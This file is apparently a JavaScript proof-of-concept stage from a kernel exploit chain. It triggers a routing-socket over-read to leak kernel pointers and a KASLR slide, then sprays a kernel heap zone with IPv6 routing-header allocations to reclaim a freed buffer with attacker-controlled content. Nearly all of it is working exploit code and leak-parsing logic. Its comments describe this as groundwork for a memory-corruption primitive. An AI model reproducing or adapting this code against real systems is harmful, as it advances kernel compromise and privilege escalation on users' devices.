// LINCHPIN probe: heap-spray x F12. F12 author+0x88 = DMAP VA of route_output's malloc(round_up
// (msglen,0x400)) msg-copy buffer, which holds our ENTIRE transmitted RTM_GET message (controlled
// content) but is FREED before route_output returns. The linchpin = make that freed chunk LIVE with
// controlled content at the SAME VA, so F7's kl_lockarg can point at it. This probe characterizes the
// reclaim determinism of that msg-copy zone (size round_up(msglen,0x400)): two F12 leaks with a
// persistent same-zone RTHDR spray in between; compare the +0x88 (buf VA) and +0x90 (buf size) slots.
//   - V2 == V1 with no spray-shift => zone reissues the SAME chunk (LIFO-ish) => a spray CAN occupy it.
//   - V2 moves / new region after spray => spray consumed the freelist => reclaim plausible (good).
//   - V1/V2 scattered unrelated => non-deterministic zone (bad; like the 2048 zone).
// Pre-primitive we CANNOT read the VA back to confirm content; this measures only reclaim determinism,
// the gating unknown. msglen chosen so the msg-copy buffer lands in the 1024 zone. DMAP_base this boot
// = per-boot (reported). Read-only, NO kernel writes/fire. Lint: ./lint.sh.

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }

const AF_ROUTE = 17, SOCK_RAW_L = 3;
const RTM_VERSION = 5, RTM_GET = 4;
const RTA_DST = 0x1, RTA_GENMASK = 0x8, RTA_AUTHOR = 0x40;
const RTM_HDR = 0x98, RTM_SEQ_MAGIC = 0x13371337, MSG_DONTWAIT = 0x80, SO_USELOOPBACK = 0x40;
const SYS_WRITE = 0x4, SYS_RECVFROM = 0x1d, SYS_SETSOCKOPT = 0x69, SYS_SOCKET = 0x61, SYS_NANOSLEEP = 0xf0;
const LVL_IPV6 = 41, OPT_RTHDR = 51;
const DMAP_BASE = 0xffffd89d00000000n;
const SPRAY_N = 24;          // persistent 1024-zone RTHDR holders sprayed between the two leaks
const SPRAY_L = 1016;        // malloc(1016) -> 1024 zone (same bucket as the 0x400 msg-copy buffer)
// SOL_SOCKET (0xffff), AF_INET, AF_INET6, SOCK_DGRAM, O_RDWR from core.js.

let st = null;

function build_rtmsg(write8, write16, write32, write64, malloc, dstmagic) {
  const dst_off = RTM_HDR, genmask_off = dst_off + 0x10, author_off = genmask_off + 0x100;
  const author_len = 0xff, msglen = author_off + 0x100;   // 0x2a8 -> msg-copy round_up(.,0x400)=0x400 (1024 zone)
  const msg = malloc(msglen);
  for (let i = 0; i < msglen; i += 8) write64(msg + i, 0n);
  write16(msg + 0x00, msglen); write8(msg + 0x02, RTM_VERSION); write8(msg + 0x03, RTM_GET);
  write32(msg + 0x0c, RTA_DST | RTA_GENMASK | RTA_AUTHOR); write32(msg + 0x14, RTM_SEQ_MAGIC);
  write8(msg + dst_off + 0x00, 0x10); write8(msg + dst_off + 0x01, AF_INET);
  write32(msg + dst_off + 0x04, 0x0100007f); write32(msg + dst_off + 0x08, dstmagic);
  write8(msg + genmask_off + 0x00, 0xff);
  write8(msg + author_off + 0x00, author_len); write8(msg + author_off + 0x01, AF_INET6);
  return { msg, msglen };
}

function poc_run() {
  const backing = native_context.stage.backing;

  const m1 = build_rtmsg(write8, write16, write32, write64, malloc, 0xdeadc0de);
  const m2 = build_rtmsg(write8, write16, write32, write64, malloc, 0xfeedface);

  const cap = 0x800;
  const reply1 = malloc(cap), reply2 = malloc(cap);
  const one = malloc(4); write32(one, 1);
  const ts = malloc(0x10); write64(ts + 0, 0n); write64(ts + 8, 10000000n);

  // persistent 1024-zone spray buffer (shared content; marker bytes throughout the tail)
  const sbuf = malloc(SPRAY_L);
  for (let i = 0; i < SPRAY_L; i += 8) write64(sbuf + i, 0xa5a5a5a5a5a5a5a5n);
  write8(sbuf + 0, 0); write8(sbuf + 1, (SPRAY_L / 8) - 1); write8(sbuf + 2, 0);
  write8(sbuf + 3, ((SPRAY_L / 8) - 1) >> 1);   // segleft = len/2 (RTHDR requires)
  write32(sbuf + 4, 0);

  st = { backing, reply1_off: reply1 - backing, reply2_off: reply2 - backing, cap, msglen: m1.msglen };

  const calls = [];
  const s1 = poc_syscall(SYS_SOCKET, [AF_ROUTE, SOCK_RAW_L, 0]);
  const o1 = poc_syscall(SYS_SETSOCKOPT, [0, SOL_SOCKET, SO_USELOOPBACK, one, 4]);
  const w1 = poc_syscall(SYS_WRITE, [0, m1.msg, m1.msglen]);
  const n1 = poc_syscall(SYS_NANOSLEEP, [ts, 0]);
  const r1 = poc_syscall(SYS_RECVFROM, [0, reply1, cap, MSG_DONTWAIT, 0, 0]);
  s1.forward = [{ to: o1, arg: 0 }, { to: w1, arg: 0 }, { to: r1, arg: 0 }];
  calls.push(s1, o1, w1, n1, r1);

  // spray the 1024 zone to reclaim the freed msg-copy chunk from leak #1
  for (let i = 0; i < SPRAY_N; i++) {
    const isk = poc_syscall(SYS_SOCKET, [AF_INET6, SOCK_DGRAM, 0]);
    const rth = poc_syscall(SYS_SETSOCKOPT, [0, LVL_IPV6, OPT_RTHDR, sbuf, SPRAY_L]);
    isk.forward = [{ to: rth, arg: 0 }];
    calls.push(isk, rth);
  }

  const s2 = poc_syscall(SYS_SOCKET, [AF_ROUTE, SOCK_RAW_L, 0]);
  const o2 = poc_syscall(SYS_SETSOCKOPT, [0, SOL_SOCKET, SO_USELOOPBACK, one, 4]);
  const w2 = poc_syscall(SYS_WRITE, [0, m2.msg, m2.msglen]);
  const n2 = poc_syscall(SYS_NANOSLEEP, [ts, 0]);
  const r2 = poc_syscall(SYS_RECVFROM, [0, reply2, cap, MSG_DONTWAIT, 0, 0]);
  s2.forward = [{ to: o2, arg: 0 }, { to: w2, arg: 0 }, { to: r2, arg: 0 }];
  calls.push(s2, o2, w2, n2, r2);

  // result slots: 0 getpid, then calls[] at 1.. in push order
  st.r1 = 5; st.r2 = 5 + 5 + 2 * SPRAY_N;  // recv1 slot, recv2 slot
  return calls;
}

function dump_leak(tag, reply_off, got) {
  const s = st;
  if (got <= 0) { beacon(tag, `recv=${got} — over-read did not fire`); flush_beacons(); return null; }
  const len = Math.min(got, s.cap);
  const b = new Uint8Array(len);
  for (let i = 0; i < len; i++) b[i] = stage_view.getUint8(reply_off + i);
  st._b = b;
  let author = -1;
  for (let i = RTM_HDR; i + 1 < len; i++) { if (b[i] === 0xff && b[i + 1] === 0x1c) { author = i; break; } }
  if (author < 0) { beacon(tag, 'AUTHOR not found'); flush_beacons(); return null; }
  const readq = (o) => { let v = 0n; for (let k = 7; k >= 0; k--) v = (v << 8n) | BigInt(b[o + k] | 0); return v; };
  const bufVA = readq(author + 0x88);   // saved rbx = msg-copy buffer DMAP VA (controlled content)
  const bufSz = readq(author + 0x90);   // saved r12 = round_up(msglen,0x400)
  const r15 = readq(author + 0xa8);     // &__stack_chk_guard (KASLR anchor)
  const slide = r15 - 0xffffffff83b5c310n;
  const phys = bufVA >= DMAP_BASE ? bufVA - DMAP_BASE : -1n;
  beacon(tag, `author+0x88(msgbuf)=0x${bufVA.toString(16)} +0x90(size)=0x${bufSz.toString(16)} phys=0x${phys.toString(16)} slide=0x${slide.toString(16)}`);
  flush_beacons();
  return { bufVA, bufSz };
}

function poc_main() {
  if (!st) { beacon('F12SPR', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const g1 = slot(st.r1), g2 = slot(st.r2);
  beacon('F12SPR', `recv1=${g1} recv2=${g2} spray_n=${SPRAY_N} spray_L=${SPRAY_L} (1024 zone)`);
  flush_beacons();

  const L1 = dump_leak('F12SPR', st.reply1_off, g1);
  const L2 = dump_leak('F12SPR', st.reply2_off, g2);

  let v;
  if (!L1 || !L2) v = 'one leak failed — rerun.';
  else {
    const d = L2.bufVA - L1.bufVA;
    const sameSize = L1.bufSz === L2.bufSz;
    if (L1.bufVA === L2.bufVA) v = `SAME msg-copy VA across both leaks (delta=0) => the 1024 zone reissued the identical chunk despite ${SPRAY_N} spray allocs in between. LIFO-ish/deterministic: a persistent spray tuned to land on this slot can hold controlled content at this leaked VA. Linchpin reclaim looks FEASIBLE; next: prove the spray actually occupies it (needs the first write, or a larger spray that displaces +0x88).`;
    else v = `msg-copy VA MOVED delta=0x${(d < 0n ? -d : d).toString(16)} (sameSize=${sameSize}) after the spray => spray consumed freelist slots. If delta tracks SPRAY_N*0x400 it is deterministic reclaim (GOOD); if scattered/unrelated the zone is non-deterministic like 2048 (BAD). Compare across runs.`;
  }
  beacon('F12SPR', `VERDICT ${v}`);
  flush_beacons();
}
